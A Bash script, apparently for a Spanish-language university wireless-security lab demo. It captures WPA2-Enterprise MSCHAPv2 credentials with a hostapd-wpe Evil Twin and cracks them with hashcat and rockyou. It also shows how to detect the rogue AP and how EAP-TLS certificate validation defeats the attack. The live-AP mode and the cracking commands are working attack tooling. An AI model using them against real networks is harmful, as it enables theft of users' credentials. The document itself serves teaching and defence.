#!/usr/bin/env bash
# =============================================================================
#  DEMO MP7b — Evil Twin WPA2-Enterprise y defensa EAP-TLS  (defensa/presentación)
#  Alcance: SOLO la red propia de laboratorio Grupo3-Lab (autorizada).
#  Modos 1-4 son SEGUROS y reproducibles (no emiten, no tocan internet).
#  El modo 5 (AP en vivo) sí levanta el Evil Twin: protege el internet antes de tocar nada.
#  Uso: ./demo_mp7b.sh [capture|crack|detect|defense|live|all|menu]
# =============================================================================
set -u
BASE="/home/emilio/Escritorio/Redes Inalambricas/MP7/MP7b"
HASH5500="$BASE/capturas/cred_mschapv2.5500"
CAPLOG="$BASE/salidas/hostapd_wpe_capture.log"
P3="$BASE/salidas/paso3_deteccion_rogue.txt"
P4LOG="$BASE/salidas/paso4_eaptls_defensa.log"
CONF_SRC="$BASE/conf/evil_twin.conf"
WORDLIST="$HOME/wordlists/rockyou.txt"
IMG=mp7b-wpe
SSID=Grupo3-Lab
CHANNEL=6

c_g=$'\e[32m'; c_b=$'\e[34m'; c_y=$'\e[33m'; c_r=$'\e[31m'; c_0=$'\e[0m'
hdr(){ echo; echo "${c_b}========================================================${c_0}";
       echo "${c_b}  $*${c_0}"; echo "${c_b}========================================================${c_0}"; }
pause(){ echo; read -rp "${c_y}[Enter para continuar]${c_0} " _; }

# Resolver adaptadores por driver (los nombres bailan entre arranques)
drv_if(){ local want=$1 d drv
  for d in /sys/class/net/*; do
    drv=$(basename "$(readlink -f "$d/device/driver" 2>/dev/null)" 2>/dev/null)
    [ "$drv" = "$want" ] && { basename "$d"; return 0; }
  done; return 1; }
intel_if(){ drv_if iwlwifi; }      # AP fiable (sostiene EAPOL)
t2u_if(){   drv_if rtl8821au; }    # estación de internet / monitor

check_env(){
  hdr "0 · Comprobación del entorno"
  echo "Kernel     : $(uname -r)"
  local II TI; II=$(intel_if) && echo "AP (Intel) : ${c_g}$II${c_0} (iwlwifi)" || echo "${c_r}No hay adaptador Intel (iwlwifi) para el AP${c_0}"
  TI=$(t2u_if) && echo "T2U        : ${c_g}$TI${c_0} (rtl8821au)" || echo "${c_y}T2U no presente (opcional)${c_0}"
  sudo docker image inspect "$IMG" >/dev/null 2>&1 && echo "Imagen     : ${c_g}$IMG OK${c_0}" || echo "${c_r}Falta la imagen Docker $IMG${c_0}"
  [ -f "$HASH5500" ] && echo "Hash m5500 : ${c_g}OK${c_0}" || echo "${c_r}Falta $HASH5500${c_0}"
  [ -f "$CAPLOG" ]   && echo "Log captura: ${c_g}OK${c_0}" || echo "${c_y}Falta $CAPLOG${c_0}"
  [ -f "$P4LOG" ]    && echo "Log defensa: ${c_g}OK${c_0}" || echo "${c_y}Falta $P4LOG${c_0}"
  command -v hashcat >/dev/null && echo "hashcat    : ${c_g}$(hashcat --version 2>/dev/null)${c_0}" || echo "${c_r}hashcat no instalado${c_0}"
  hashcat -I 2>/dev/null | grep -qi 'PoCL' && echo "backend CPU: ${c_g}pocl OK${c_0} (m5500 corre en CPU)" || echo "${c_y}pocl no detectado (instala 'pocl' para crackear m5500)${c_0}"
  return 0
}

demo_capture(){
  hdr "1 · Evidencia — credenciales MSCHAPv2 capturadas por el Evil Twin"
  [ -f "$CAPLOG" ] || { echo "${c_r}No existe $CAPLOG${c_0}"; return; }
  echo "Del log de hostapd-wpe (cliente SIN validar certificado):"
  grep -iE 'username:|challenge:|response:' "$CAPLOG" 2>/dev/null | sed 's/^\s*/   /' | head -6
  echo
  echo "Línea lista para hashcat (modo 5500 = NetNTLMv1/MSCHAPv2):"
  sed 's/^/   /' "$HASH5500" 2>/dev/null
  echo; echo "${c_g}Lectura:${c_0} el cliente completó el túnel PEAP contra NUESTRO RADIUS y expuso el hash."
}

demo_crack(){
  hdr "2 · Cracking EN VIVO del MSCHAPv2 capturado (CPU/pocl)"
  [ -f "$HASH5500" ] || { echo "${c_r}No existe $HASH5500${c_0}"; return; }
  command -v hashcat >/dev/null || { echo "${c_r}hashcat no disponible${c_0}"; return; }
  [ -f "$WORDLIST" ] || { echo "${c_r}No existe el diccionario $WORDLIST${c_0}"; return; }
  echo "hashcat -m 5500 (se ignora CUDA: el modo 5500 no corre en esta GPU; va por CPU/pocl)."
  echo "Diccionario: rockyou.  --potfile-disable para crackear desde cero."
  echo
  local T; T=$(mktemp -d)
  sudo hashcat -m 5500 "$HASH5500" "$WORDLIST" \
       --potfile-disable --backend-ignore-cuda -D 1 --status --status-timer=2 -w 3 --force 2>/dev/null \
       | tee "$T/log.txt" | grep -iE 'Recovered|Speed\.#|Status\.|Candidates' | head -16
  echo
  # challenge = último campo del hash; en la línea crackeada va seguido de ':<plano>'
  local CHAL PASS
  CHAL=$(awk -F: '{print $NF}' "$HASH5500" | tr -d '[:space:]')
  PASS=$(grep -aE ":$CHAL:" "$T/log.txt" | tail -1 | sed "s/.*:$CHAL://")
  echo "Credencial recuperada:"
  echo "   ${c_g}usuario = alumno1   contraseña = ${PASS:-<no crackeada>}${c_0}"
  rm -rf "$T"
  echo "${c_g}Lectura:${c_0} contraseña débil (en rockyou) ⇒ cae al instante. Pero el problema de raíz"
  echo "         es el ROBO de la credencial: con EAP-TLS no habría hash que crackear."
}

demo_detect(){
  hdr "3 · Detección del rogue AP (lado defensivo)"
  if [ -f "$P3" ]; then
    echo "Evidencia registrada:"; sed 's/^/   /' "$P3"
  else
    echo "${c_y}No hay evidencia guardada de detección.${c_0}"
  fi
  echo; echo "${c_g}Señales que delatan al Evil Twin:${c_0}"
  echo "   · SSID 802.1X ($SSID) anunciado por un BSSID cuyo OUI es de NIC de laptop (no AP)."
  echo "   · AP no inventariado, aparición súbita y potencia variable."
  echo "   · Un WIDS/Kismet lo marca como rogue / SSID sospechoso."
}

demo_defense(){
  hdr "4 · Defensa EAP-TLS — el cliente que valida la CA RECHAZA el AP falso"
  [ -f "$P4LOG" ] || { echo "${c_r}No existe $P4LOG${c_0}"; return; }
  echo "Del log, el cliente que valida el certificado:"
  grep -iE 'EAP type: 13|unknown ca|EAP-FAILURE|authentication failed' "$P4LOG" 2>/dev/null | sed 's/^/   /' | head -8
  echo
  echo "¿Se filtró challenge/response de ese cliente?  (lo esperado: NADA)"
  local N; N=$(grep -icE 'challenge:|response:' "$P4LOG" 2>/dev/null)
  echo "   Líneas challenge/response en el log: $N  (corresponden al cliente de control SIN validar)"
  echo; echo "${c_g}Lectura:${c_0} la alerta 'unknown ca' es el cliente rechazando el certificado del AP."
  echo "         Mismo AP falso: el que valida la CA no entrega nada; el que no valida, sí."
}

# ---- Modo 5: AP EN VIVO (presencial). Protege el internet antes de tocar interfaces. ----
LIVE_AP_IF=""; LIVE_GW=""
live_start(){
  hdr "5 · Evil Twin EN VIVO (demo presencial)"
  local AP NET GW
  AP=$(intel_if) || { echo "${c_r}Sin adaptador Intel para el AP.${c_0}"; return 1; }
  NET=$(ip route get 1.1.1.1 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="dev"){print $(i+1);exit}}')
  GW=$(ip route get 1.1.1.1 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="via"){print $(i+1);exit}}')
  echo "AP (Intel): $AP   | internet actual por: ${NET:-?}"
  if [ "$NET" = "$AP" ]; then
    local TI; TI=$(t2u_if)
    if [ -n "$TI" ] && timeout 6 ping -c1 -W2 -I "$TI" 1.1.1.1 >/dev/null 2>&1 && [ -n "$GW" ]; then
      echo "${c_y}El internet va por el Intel; lo muevo al T2U ($TI) antes de tomar el Intel…${c_0}"
      sudo ip route replace default via "$GW" dev "$TI" metric 50
      LIVE_GW="$GW"
      sleep 1
      timeout 6 ping -c1 -W2 1.1.1.1 >/dev/null 2>&1 && echo "${c_g}Internet OK por $TI.${c_0}" \
        || { echo "${c_r}No pude asegurar internet por $TI; aborto para no cortar la red.${c_0}"; sudo ip route del default via "$GW" dev "$TI" metric 50 2>/dev/null; return 1; }
    else
      echo "${c_r}El internet va por el Intel y el T2U no da salida. Conecta el T2U a internet (o usa cable) y reintenta.${c_0}"
      return 1
    fi
  fi
  # preparar Intel como AP
  LIVE_AP_IF="$AP"
  sudo nmcli dev set "$AP" managed no 2>/dev/null
  sudo ip link set "$AP" down 2>/dev/null; sudo iw dev "$AP" set type managed 2>/dev/null
  sudo ip link set "$AP" up 2>/dev/null; sudo iw dev "$AP" set power_save off 2>/dev/null
  local CONF_RUN; CONF_RUN=$(mktemp /tmp/evil_demo_XXXX.conf)
  sed -e "s/^interface=.*/interface=$AP/" -e "s/^channel=.*/channel=$CHANNEL/" "$CONF_SRC" > "$CONF_RUN"
  sudo docker rm -f evil_twin >/dev/null 2>&1
  sudo docker run -d --rm --name evil_twin --privileged --net=host -v "$CONF_RUN":/tmp/evil.conf "$IMG" hostapd-wpe /tmp/evil.conf >/dev/null 2>&1
  sleep 5
  if sudo docker logs evil_twin 2>&1 | grep -q AP-ENABLED; then
    echo "${c_g}Evil Twin '$SSID' (canal $CHANNEL) ACTIVO en $AP.${c_0}"
    echo "Pasos: (a) conecta el cliente SIN validar → verás la captura; (b) crackea con la opción 2;"
    echo "       (c) conecta el cliente EAP-TLS → verás 'unknown ca' (sin fuga)."
    echo; echo "${c_y}Mostrando el log en vivo (Ctrl-C para volver al menú)…${c_0}"
    trap 'echo' INT
    sudo docker logs -f evil_twin 2>&1 | grep --line-buffered -iE 'associat|Identity|username|challenge|response|unknown ca|EAP-FAILURE|AP-ENABLED'
    trap - INT
  else
    echo "${c_r}El AP no habilitó. Log:${c_0}"; sudo docker logs evil_twin 2>&1 | tail -15
  fi
  rm -f "$CONF_RUN"
}
live_stop(){
  sudo docker rm -f evil_twin >/dev/null 2>&1
  if [ -n "$LIVE_AP_IF" ]; then
    sudo iw dev "$LIVE_AP_IF" set type managed 2>/dev/null
    sudo nmcli dev set "$LIVE_AP_IF" managed yes 2>/dev/null
    LIVE_AP_IF=""
  fi
  if [ -n "$LIVE_GW" ]; then
    local TI; TI=$(t2u_if); [ -n "$TI" ] && sudo ip route del default via "$LIVE_GW" dev "$TI" metric 50 2>/dev/null
    LIVE_GW=""
  fi
}

cleanup(){ live_stop; sudo pkill -9 airodump-ng 2>/dev/null; }

menu(){
  while true; do
    hdr "DEMO MP7b — menú"
    cat <<EOF
  1) Evidencia: credenciales MSCHAPv2 capturadas
  2) Cracking EN VIVO del hash (CPU) -> password1
  3) Detección del rogue AP (defensiva)
  4) Defensa EAP-TLS: cliente rechaza el AP (unknown ca)
  5) [PRESENCIAL] Evil Twin EN VIVO (protege internet)   -- opcional
  6) Todo lo seguro en secuencia (1->2->3->4)
  0) Salir
EOF
    read -rp "Opción: " op
    case "$op" in
      1) demo_capture; pause;;
      2) demo_crack; pause;;
      3) demo_detect; pause;;
      4) demo_defense; pause;;
      5) live_start; live_stop; pause;;
      6) demo_capture; pause; demo_crack; pause; demo_detect; pause; demo_defense; pause;;
      0) cleanup; echo "Listo."; exit 0;;
      *) echo "Opción inválida";;
    esac
  done
}

trap cleanup EXIT
check_env
case "${1:-menu}" in
  capture) demo_capture;;
  crack)   demo_crack;;
  detect)  demo_detect;;
  defense) demo_defense;;
  live)    live_start; live_stop;;
  all)     demo_capture; demo_crack; demo_detect; demo_defense;;
  menu|*)  menu;;
esac
